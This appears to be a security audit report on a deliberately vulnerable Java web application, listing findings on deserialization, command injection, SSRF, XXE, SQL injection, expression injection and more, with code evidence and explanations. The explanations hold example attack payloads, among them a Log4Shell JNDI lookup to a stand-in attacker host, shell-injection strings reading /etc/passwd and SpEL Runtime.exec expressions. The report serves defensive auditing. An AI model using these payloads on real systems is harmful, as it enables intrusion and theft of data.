
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Unauthenticated RMI endpoint exposed to arbitrary deserialization attacks
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-502
- **Evidence**:
```java
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The application starts an RMI registry on port 1099 with no authentication, transport-level security (no SSL/TLS), or access restriction. Java RMI endpoints (both the registry and the exported remote object on an ephemeral port) accept arbitrary serialized Java objects from any client that can reach the port. An attacker with network access can send crafted serialized payloads (e.g., via ysoserial) to exploit known gadget chains present on the classpath, resulting in remote code execution, or can abuse the registry to load attacker-controlled classes. Binding to all interfaces (default) makes this reachable from any network the host is attached to. Mitigations: restrict access (firewall/localhost binding), enable `java.rmi.server.hostname` controls and a security manager/serialization filters (`sun.rmi.registry.registryFilter`, JEP 290 object input filters), or use TLS with client authentication.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS command injection via user-controlled `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a command string executed by `sh -c`. An attacker can request `/codeinject?filepath=/tmp;cat /etc/passwd` (or use `|`, `&&`, backticks, `$(...)`) to execute arbitrary commands on the server with the privileges of the application, leading to full system compromise.

### [CRITICAL] OS command injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` HTTP header is concatenated into a shell command. Sending `Host: hacked;cat /etc/passwd` (e.g., via `curl -H 'Host: hacked;cat /etc/passwd' http://host/codeinject/host`) executes arbitrary commands on the server.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected Origin in Access-Control-Allow-Origin with Credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28-29`
- **CWE**: CWE-942 / CWE-346
- **Evidence**:
```
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint reflects any attacker-supplied `Origin` header verbatim into `Access-Control-Allow-Origin` while enabling `Access-Control-Allow-Credentials: true`. An attacker hosting a malicious page can make a victim's browser send a credentialed cross-origin request (e.g., `fetch("https://victim/cors/vuln/origin", {credentials:"include"})`) and read the response (the user's private `info` data) via JavaScript, fully defeating the same-origin policy for authenticated users.

### [HIGH] Reflected Origin with Credentials Bypassing Whitelist via Null Origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:110-114`
- **CWE**: CWE-942
- **Evidence**:
```
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
```
- **Explanation**: The whitelist check is only applied when `Origin` is non-null, but the header is then set unconditionally. If `SecurityUtil.checkURL` can be bypassed (e.g., origins like `http://joychou.org.evil.com` or `http://evil.com/joychou.org` depending on its implementation — common flaws in URL-based allowlist checks), or if the check treats null-origin requests as trusted while still echoing a controlled value, an attacker can get arbitrary origins reflected with credentials enabled, allowing cross-origin theft of `LoginUtils.getUserInfo2JsonStr(request)` user data. Additionally, the check-then-set logic means any weakness in `checkURL` directly becomes a credentialed CORS bypass.

### [MEDIUM] Overly Permissive Wildcard CORS
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint sets `Access-Control-Allow-Origin: *`, allowing any website to read the response (sensitive user info: name and phone number) via JavaScript from any origin. While credentials cannot be attached with a wildcard, the data itself is exposed to any origin without authentication checks visible in this code, leaking personal information cross-origin.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49-50`
- **CWE**: CWE-502
- **Evidence**:
```
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie value is fully attacker-controlled and is Base64-decoded then passed directly to a native `ObjectInputStream.readObject()` with no class filtering. An attacker can supply a ysoserial gadget-chain payload (e.g. CommonsCollections) in the cookie to achieve unauthenticated remote code execution on the server.

### [CRITICAL] Jackson polymorphic deserialization via `enableDefaultTyping` (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91-93`
- **CWE**: CWE-502
- **Evidence**:
```
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
...
Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `payload` request parameter is deserialized with default typing enabled, allowing the attacker to specify arbitrary classes (e.g. JNDI-based gadgets like `JndiRealmFactory`, as hinted in the comment on line 87). This enables remote code execution via well-known Jackson polymorphic typing gadget chains.

### [MEDIUM] Blacklist-based deserialization filter is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-693
- **Evidence**:
```
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: Deserialization is protected only by a class blacklist (`AntObjectInputStream`). Blacklists are inherently incomplete — any gadget class not on the list (including gadgets from other libraries on the classpath) still allows RCE. An allowlist or `ObjectInputFilter` should be used instead.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson deserialization of untrusted user input (RCE via autotype gadget)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The endpoint parses attacker-controlled POST body with `JSON.parseObject` without disabling autotype. Depending on the fastjson version, `{"@type":...}` gadget chains (e.g., TemplatesImpl, JdbcRowSetImpl JNDI lookup) can be triggered, leading to remote code execution or SSRF/JNDI injection. The `main` method at line 33 even demonstrates a working TemplatesImpl RCE payload, confirming the vulnerable fastjson usage pattern. An attacker simply POSTs a crafted `@type` payload to `/fastjson/deserialize` to achieve RCE.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal via attacker-controlled filename in file upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62` (also lines 92, 144)
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `MultipartFile.getOriginalFilename()` is fully controlled by the client. A filename such as `../../etc/cron.d/pwn` or `../webapps/app/shell.jsp` escapes the `/tmp/` directory, allowing arbitrary file write anywhere the application user has permission (e.g., overwriting cron jobs, SSH keys, or webapp JSPs for RCE). The same flaw exists in `uploadPicture` (line 92/144), where the suffix whitelist does not prevent traversal — e.g. `../../etc/cron.d/x.jpg` passes all three checks (suffix `.jpg`, benign MIME, valid image content) yet writes outside `/tmp/`.

### [MEDIUM] Unrestricted file upload to web-accessible/predictable location enables stored XSS or code execution
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:50-74`
- **CWE**: CWE-434
- **Evidence**:
```java
@PostMapping("/upload")
public String singleFileUpload(@RequestParam("file") MultipartFile file, ...) {
    ...
    byte[] bytes = file.getBytes();
    Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
    Files.write(path, bytes);
```
- **Explanation**: The `/file/upload` endpoint has no validation of file type, content, or extension at all. Any file (HTML, SVG, JSP, WAR, etc.) can be uploaded with an attacker-chosen name. If `/tmp` content is served or the file is later moved/served by the web server, this leads to stored XSS (HTML/SVG) or remote code execution (JSP/webshell). Combined with the path traversal above, an attacker can directly plant a webshell into the application's webroot.

## src/main/java/org/joychou/controller/Jwt.java

### [HIGH] JWT signature not verified when parsing token (authentication bypass)
- **File**: `src/main/java/org/joychou/controller/Jwt.java:60`
- **CWE**: CWE-347
- **Evidence**:
```java
String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
```
- **Explanation**: The `/jwt/getName` endpoint takes the `USER_COOKIE` JWT directly from the client and passes it to `JwtUtils.getNicknameByJavaJwt`, which (in this codebase) uses `JWT.decode(token)` — parsing the claims **without verifying the signature**. An attacker can forge an arbitrary JWT (e.g., `{"username":"admin"}` with any algorithm/secret, or `alg: none`) and have the application accept the forged identity claim. Any logic trusting this nickname for authorization decisions is bypassable, leading to impersonation of other users.

### [LOW] Session cookie missing HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);
cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT bearer token cookie is set with `Secure` but without `HttpOnly`. Any XSS in the application can read `USER_COOKIE` via `document.cookie` and exfiltrate the valid 24-hour JWT, allowing session hijacking.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – JNDI lookup injection via user-controlled log input
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (improper neutralization of special elements in expression language statement) / CWE-502
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The attacker-supplied `token` request parameter is passed directly to Log4j2 logging. If a vulnerable Log4j2 version (< 2.15, per the comment "Fix: Update log4j to lastet version") is on the classpath, the message is interpolated and `${jndi:ldap://attacker.com/x}` triggers a JNDI lookup, causing the server to fetch and deserialize/load an attacker-controlled LDAP/RMI resource — leading to unauthenticated remote code execution (Log4Shell, CVE-2021-44228). An attacker simply sends `GET /log4j?token=${jndi:ldap://evil.com/a}`.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal in `/path_traversal/vul` endpoint
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
```
- **Explanation**: The `filepath` request parameter is used directly to read a file with no validation or canonicalization. An attacker can supply `filepath=../../../../../etc/passwd` (as the comment itself demonstrates) or an absolute path like `/etc/shadow` to read arbitrary files readable by the application process. The file contents are returned Base64-encoded in the HTTP response, giving unauthenticated arbitrary file disclosure (source code, configuration files with credentials, etc.). The `/path_traversal/sec` endpoint shows the intended fix (path filtering) is absent here.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress expression injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94
- **Evidence**:
```
String express = WebUtils.getRequestBody(req);
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The raw HTTP request body is passed directly to `ExpressRunner.execute` without any sandboxing. QLExpress allows full Java syntax, so an attacker can POST e.g. `new java.net.URLClassLoader([new java.net.URL('http://attacker:8888/')]).loadClass('Hello').newInstance()` (as shown in the code comment) or `Runtime.getRuntime().exec("...")` to achieve unauthenticated remote code execution on the server.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec`, allowing an unauthenticated attacker to execute arbitrary OS commands (e.g. `/rce/runtime/exec?cmd=id`) and read the output in the response.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: User-controlled `cmd` is executed via `/bin/sh -c`, enabling arbitrary command execution with shell metacharacters (e.g. `?cmd=id`).

### [CRITICAL] Remote Code Execution via ScriptEngine loading attacker URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is injected into a `load()` call evaluated by the Nashorn engine. An attacker hosts a malicious JS file that calls `java.lang.Runtime.getRuntime().exec(...)` and passes its URL, achieving full RCE on the server.

### [CRITICAL] Unsafe YAML Deserialization Leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: `new Yaml()` without `SafeConstructor` allows arbitrary Java object instantiation via `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[...]]]` payloads, giving remote code execution from the attacker-supplied `content` parameter.

### [CRITICAL] Arbitrary Code Execution via GroovyShell
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` request parameter is evaluated as Groovy code, allowing unauthenticated arbitrary code/command execution (e.g. `"id".execute()`).

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query and executed with a `Statement`. An attacker can inject e.g. `?username=' or '1'='1` to bypass the WHERE clause or use UNION/error-based payloads to extract arbitrary data (including password hashes) from the database.

### [CRITICAL] SQL Injection despite PreparedStatement (concatenation before prepare)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The user input is concatenated into the SQL string before it is passed to `prepareStatement`, so the prepared statement provides no protection. Injecting `?username=joychou' or 'a'='a` returns all users; UNION-based payloads can dump the entire database.

### [CRITICAL] SQL Injection via MyBatis `${}` interpolation (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: The mapper `findByUserNameVuln01` uses `${username}` (as documented in the comment: `username = 'joychou' or '1'='1'`), which performs raw string interpolation. An attacker injects `' or '1'='1` to return all user records, or UNION-based payloads to extract arbitrary tables/columns.

### [CRITICAL] SQL Injection via MyBatis `${}` interpolation (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: Same `${}` interpolation pattern in a LIKE clause. Injected quotes break out of the string (`' or '1'='1`), allowing authentication bypass-style data exposure and full database extraction via UNION or stacked techniques depending on driver configuration.

### [HIGH] SQL Injection in ORDER BY clause (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is interpolated into an `ORDER BY` clause where parameterization is impossible, so `${sort}` is used. An attacker can inject arbitrary SQL after the ORDER BY (e.g. `?sort=id desc--` as shown in the comment, or `(select case when (subquery) then 1 else 2 end)`) to perform boolean-based blind extraction of the entire database.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF via user-controlled URL in multiple endpoints
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` request parameter is passed directly to `HttpUtils.URLConnection` with no validation. An attacker can supply `file:///etc/passwd`, `http://169.254.169.254/latest/meta-data/`, or internal service URLs to read local files, access cloud metadata credentials, or scan the internal network. The response body is returned to the attacker, making it a fully exploitable read-SSRF.

### [CRITICAL] SSRF with arbitrary protocol support (file/ftp/jar/netdoc) via openStream
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```
URL u = new URL(url);
inputStream = u.openStream(); // send request
```
- **Explanation**: No protocol or host validation before `new URL(url).openStream()`. Supports `file`, `ftp`, `jar`, `netdoc` protocols. `file:///etc/passwd` reads local files streamed back in the HTTP response; `jar:` URLs can even enable remote code execution in some setups. Also, the filename derived from the URL is reflected into the `content-disposition` header without sanitization, enabling HTTP response header injection via CRLF in the URL (e.g. `?url=http://a/x%0d%0aSet-Cookie:...`).

### [CRITICAL] SSRF via HttpAsyncClients without any check
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: User-controlled URL fetched with no SSRF checks and redirects followed by default; attacker can reach internal services/cloud metadata and read the response.

### [HIGH] SSRF via Hutool HttpUtil.get without validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: Unvalidated user URL passed to `HttpUtil.get`; attacker can request internal network resources and receive the response body.

### [HIGH] SSRF via RestTemplate without validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    ...
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: No `checkSSRF` or hook applied; follows redirects, so even an initial allowlist would be bypassable. Attacker can access internal hosts and read responses.

### [HIGH] DNS rebinding bypass of SSRF check (TOCTOU)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918
- **Evidence**:
```
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
    return "Dangerous url";
}
return HttpUtil.get(url);
```
- **Explanation**: The URL is validated by DNS resolution, then fetched separately — a classic time-of-check/time-of-use gap. The attacker uses a DNS name that alternates between a public IP (passing the check) and an internal IP (served at fetch time). Explicitly setting the negative TTL to 0 facilitates rebinding. Internal services can be accessed despite the check.

### [HIGH] SSRF via HttpURLConnection without protocol check
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: No `isHttp` check or SSRF hook; user URL is fetched and returned, allowing access to internal services and cloud metadata endpoints.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (RCE) via Velocity.evaluate
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    ...
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The unauthenticated `template` request parameter is passed directly into `Velocity.evaluate`, which evaluates it as a Velocity template. An attacker can inject template directives such as `#set($e="e");$e.getClass().forName("java.lang.Runtime")...` to invoke arbitrary Java methods, achieving unauthenticated remote code execution on the server.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```
ExpressionParser parser = new SpelExpressionParser();
return parser.parseExpression(value).getValue().toString();
```
- **Explanation**: The user-supplied `value` request parameter is parsed and evaluated directly as a SpEL expression with the default (powerful) evaluation context. An attacker can send `?value=T(java.lang.Runtime).getRuntime().exec("open -a Calculator")` (or any arbitrary Java code, e.g. `new java.io...`) to achieve unauthenticated remote code execution on the server.

### [CRITICAL] SpEL Template Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-40`
- **CWE**: CWE-917
- **Evidence**:
```
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: User-controlled `value` is parsed with `TemplateParserContext` and evaluated against a `StandardEvaluationContext`, which permits type references and method invocation. An attacker sends `?value=#{T(java.lang.Runtime).getRuntime().exec('calc')}` to execute arbitrary OS commands, resulting in full server compromise.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect via user-controlled URL in redirect view
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-33`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name with no validation or whitelist check. An attacker can craft a link like `/urlRedirect/redirect?url=https://evil.example.com` and any user clicking it is redirected to an attacker-controlled site, enabling phishing and credential-harvesting campaigns that appear to originate from the trusted application.

### [HIGH] Open redirect via user-controlled Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` parameter is placed directly into the `Location` header with no validation. An attacker can force a 301 redirect to any external site (`/urlRedirect/setHeader?url=https://evil.example.com`). Because it is a permanent 301, browsers and intermediaries may cache the redirect, amplifying the phishing impact.

### [HIGH] Open redirect via sendRedirect with unvalidated input
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `sendRedirect` is called with the raw `url` request parameter. An attacker can redirect victims to arbitrary external URLs (`/urlRedirect/sendRedirect?url=https://evil.example.com`), enabling phishing and abuse of the application's trusted domain in link-based attacks. The secure variant (`sendRedirect/sec`) exists in the same file but is not applied here.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unencoded request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned directly in the HTTP response body without any HTML encoding. An attacker can craft a URL like `/xss/reflect?xss=<script>alert(1)</script>` and trick a victim into visiting it; the injected script executes in the victim's browser in the application's origin, enabling cookie theft, session hijacking, or phishing.

### [HIGH] Stored XSS via cookie value reflected without encoding
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-44, 57-58`
- **CWE**: CWE-79
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
...
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: Step 1 stores an attacker-controlled string in the `xss` cookie without validation; Step 2 returns the cookie value verbatim in the response body. An attacker sets the cookie (e.g., via a subdomain cookie-injection attack, or by luring the victim to the store endpoint) containing `<script>...</script>`, and the payload executes when the victim visits `/xss/stored/show`. Impact: script execution in the trusted origin, session/credential theft.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] XStream insecure deserialization RCE via AnyTypePermission
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML from the request body with `AnyTypePermission.ANY`, allowing arbitrary class instantiation. An attacker can POST a crafted XML payload (e.g., `ProcessBuilder`/`EventHandler`-based gadget chains) to `/xstream` with `Content-Type: application/xml` to achieve remote code execution on the server, regardless of XStream version since type filtering is explicitly disabled.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE in XMLReader via XMLReaderFactory
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: User-supplied POST body is parsed by a default XMLReader with external entities enabled. An attacker can send a DOCTYPE with an external entity (e.g. `file:///etc/passwd` or `http://attacker/`) to read local files or perform SSRF. The response is not echoed, but error messages/exceptions may leak data; out-of-band (blind XXE) exfiltration works regardless.

### [HIGH] XXE in SAXBuilder (JDOM2)
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: Default SAXBuilder resolves external entities from attacker-controlled XML, enabling local file read and SSRF (blind/OOB).

### [HIGH] XXE in SAXReader (dom4j)
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j SAXReader with default settings parses external entities from user input, allowing file disclosure and SSRF.

### [HIGH] XXE in SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());
```
- **Explanation**: SAXParserFactory is not hardened (no disallow-doctype-decl / external-entity features), so attacker XML with external entities is resolved — file read and SSRF.

### [HIGH] XXE in Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Apache Commons Digester parses attacker XML with external entity resolution enabled, enabling local file read and SSRF.

### [HIGH] XXE in DocumentBuilder with response echo
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-255`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: Non-hardened DocumentBuilderFactory parses user XML and the parsed node content is returned in the HTTP response — a fully exploitable, non-blind XXE allowing direct local file disclosure (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">`).

### [HIGH] XXE via XInclude
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
...
Document document = db.parse(is);
```
- **Explanation**: XInclude is explicitly enabled without disabling external entities, so an attacker can use `<xi:include href="file:///etc/passwd" parse="text"/>` to read local files or trigger SSRF.

### [HIGH] XXE in XMLReader obtained from SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: Unhardened parser resolves external entities in attacker-controlled XML — local file read and SSRF.

### [HIGH] XXE in DocumentHelper (dom4j)
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` resolves external entities on dom4j versions below 2.1.1 (as noted in the code comment referencing the ENTITY fix), enabling file read/SSRF via attacker-supplied XML.

### [HIGH] XXE via Spring Data ProjectedPayload (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-437`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
...
@ProjectedPayload
public interface UserPayload {
    @XBRead("//userName")
    String getUserName();
}
```
- **Explanation**: XMLBeam projection of an XML request body without entity hardening is vulnerable to CVE-2018-1259: attacker-supplied DOCTYPE/external entities are resolved, allowing arbitrary local file read and SSRF.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XXE via malicious XLSX upload (Apache POI OOXML parsing)
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
